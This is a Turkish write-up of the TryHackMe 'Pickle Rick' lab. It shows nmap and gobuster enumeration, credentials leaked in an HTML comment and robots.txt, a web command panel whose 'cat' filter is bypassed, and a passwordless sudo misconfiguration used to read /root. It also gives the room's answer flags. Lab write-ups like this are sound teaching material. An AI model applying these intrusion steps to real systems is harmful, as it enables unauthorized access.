# 🥒 TryHackMe: Pickle Rick — Write-Up

![Platform](https://img.shields.io/badge/Platform-TryHackMe-212C42?style=flat-square&logo=tryhackme&logoColor=white)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=flat-square)
![Category](https://img.shields.io/badge/Category-Web%20Exploitation%20%2F%20CTF-blue?style=flat-square)

---

## 📌 Genel Bakış

* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Oda:** [Pickle Rick](https://tryhackme.com/room/picklerick)
* **Kategori:** Web İstismarı (Web Exploitation), CTF
* **Temel Konseptler:** Web keşfi (enumeration), kaynak kodu analizi, dizin brute-force, komut enjeksiyonu (command injection), yetki yükseltme (privilege escalation)

---

## 📖 Senaryo

Rick ve Morty temalı bir CTF. **Rick kendini yanlışlıkla bir turşuya (pickle) çevirmiş** ve geri dönemiyor. Bizden, onu tekrar insana çevirecek iksir için gereken **3 gizli malzemeyi (ingredient)** bulmamızı istiyor. Bunun için bir web sunucusunu istismar edip makineye sızmamız ve dosya sistemindeki malzemeleri bulmamız gerekiyor.

```mermaid
graph LR
    A["🔍 Keşif<br/>(Nmap)"] --> B["🌐 Web Enumerasyonu<br/>(kaynak kod + robots.txt + gobuster)"]
    B --> C["🔑 Giriş<br/>(login.php)"]
    C --> D["💻 Komut Paneli<br/>(portal.php)"]
    D --> E["🥒 3 Malzeme<br/>(find + sudo)"]
```

---

## 🛠️ Aşama Aşama Çözüm

### 1. Seviye: Keşif (Reconnaissance)

Hedef makineye servis/versiyon taraması ile başlıyoruz.

```bash
nmap -sV -sC 10.112.179.251
```

**Sonuç — iki açık port:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Rick is sup4r cool
```

* **22 (SSH):** Açık, ancak elimizde kimlik bilgisi yok (ve bu odada bir çıkmaz sokak).
* **80 (HTTP):** *"Rick is sup4r cool"* başlıklı Apache sunucusu. **Asıl saldırı yüzeyimiz burası.**

---

### 2. Seviye: Web Enumerasyonu

#### 2.1 Kaynak Kod → Kullanıcı Adı

`http://10.112.179.251` açılıp sayfa kaynağına bakıldığında (`Ctrl+U`), gizli bir HTML yorumu kullanıcı adını sızdırıyor:

```html
<!--
  Note to self, remember username!
  Username: R1ckRul3s
-->
```

> 🧑 **Kullanıcı adı:** `R1ckRul3s`

#### 2.2 robots.txt → Şifre

`robots.txt` her zaman kontrol edilmesi gereken standart bir keşif noktasıdır:

```bash
curl -s http://10.112.179.251/robots.txt
```

```text
Wubbalubbadubdub
```

Rick'in dizideki meşhur repliği — bu bizim şifremiz.

> 🔑 **Şifre:** `Wubbalubbadubdub`

#### 2.3 Dizin Brute-Force → Giriş Paneli

Gizli sayfaları `gobuster` ile buluyoruz:

```bash
gobuster dir -u http://10.112.179.251 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```

**Önemli bulgular:**

```text
/login.php    (Status: 200)          ← giriş sayfası
/portal.php   (Status: 302 → login)  ← komut paneli (yetki gerekli)
/denied.php   (Status: 302 → login)
/robots.txt   (Status: 200)
/assets       (Status: 301)
```

---

### 3. Seviye: Erişim Sağlama

`http://10.112.179.251/login.php` adresine gidip topladığımız bilgilerle giriş yapıyoruz:

* **Username:** `R1ckRul3s`
* **Password:** `Wubbalubbadubdub`

Giriş başarılı olunca **`portal.php`** sayfasına yönleniyoruz. Burada bir **Komut Paneli (Command Panel)** var — girdiğimiz komutları sunucuda (`www-data` kullanıcısı olarak) çalıştıran bir giriş kutusu. İşte dayanağımız (foothold) bu.

---

### 4. Seviye: Komut Panelini İstismar Etme

#### 4.1 `cat` Komutu Filtreli

Panel `cat` komutunu engelliyor. Sorun değil — aynı işi yapan bir sürü alternatif var:

```text
less   more   head   tail   grep   strings   nl   tac   sed   awk
```

#### 4.2 `find` ile Tüm Malzeme Dosyalarını Bulma

Klasör klasör gezmek yerine tüm dosya sistemini tek komutla tarıyoruz:

```bash
sudo find / -iname "*ingred*" 2>/dev/null
```

```text
/var/www/html/Sup3rS3cretPickl3Ingred.txt
/home/rick/second ingredients
```

> ⚠️ **Not:** Bu panelde `cd` kalıcı değildir (her komut sıfırdan yeni bir kabukta çalışır), bu yüzden her zaman **tam yol (absolute path)** kullanılır.

---

### 5. Seviye: Üç Malzeme

#### 🥒 1. Malzeme — Web kök dizininde

```bash
less /var/www/html/Sup3rS3cretPickl3Ingred.txt
```

```text
mr. meeseek hair
```

#### 🥒 2. Malzeme — Rick'in home dizininde

Dosya adında boşluk olduğu için tırnak içine alıyoruz:

```bash
less "/home/rick/second ingredients"
```

```text
1 jar of pickle juice
```

#### 🥒 3. Malzeme — /root içinde (Yetki Yükseltme)

Komut paneli `www-data` olarak çalıştığından `/root` okunamaz. Önce sudo yetkilerine bakıyoruz:

```bash
sudo -l
```

```text
(ALL : ALL) ALL        # www-data, şifresiz olarak her komutu root yetkisiyle çalıştırabiliyor
```

Bu yanlış yapılandırma sayesinde komutların başına `sudo` eklemek yeterli:

```bash
sudo ls /root/
sudo less /root/3rd.txt
```

```text
fleeb juice
```

---

## 📊 Cevaplar

| # | Soru | Cevap |
| :--- | :--- | :--- |
| 1 | İlk malzeme (first ingredient) | `mr. meeseek hair` |
| 2 | İkinci malzeme (second ingredient) | `1 jar of pickle juice` |
| 3 | Son ve nihai malzeme (last ingredient) | `fleeb juice` |

---

## 💡 Çıkarımlar

* **İstemci tarafındaki sırlara asla güvenme** — kimlik bilgileri bir HTML yorumunda ve `robots.txt` içinde açıkça duruyordu.
* **Sistematik keşif yap** — `robots.txt`, kaynak kod incelemesi ve dizin brute-force; her biri bulmacanın bir parçasını verdi.
* **Kabuğa ulaşan girdi tehlikelidir** — komut paneli kullanıcı girdisini doğrudan işletim sistemine iletti. `cat` komutunu kara listeye almak gerçek bir koruma değildir; onlarca alternatifi var.
* **En az yetki (least privilege) önemlidir** — `www-data` kullanıcısının şifresiz `sudo ALL` yetkisi, bir web dayanağını anında root'a çeviriyor.

---
[← Ana Sayfaya Dön](../../README.md)
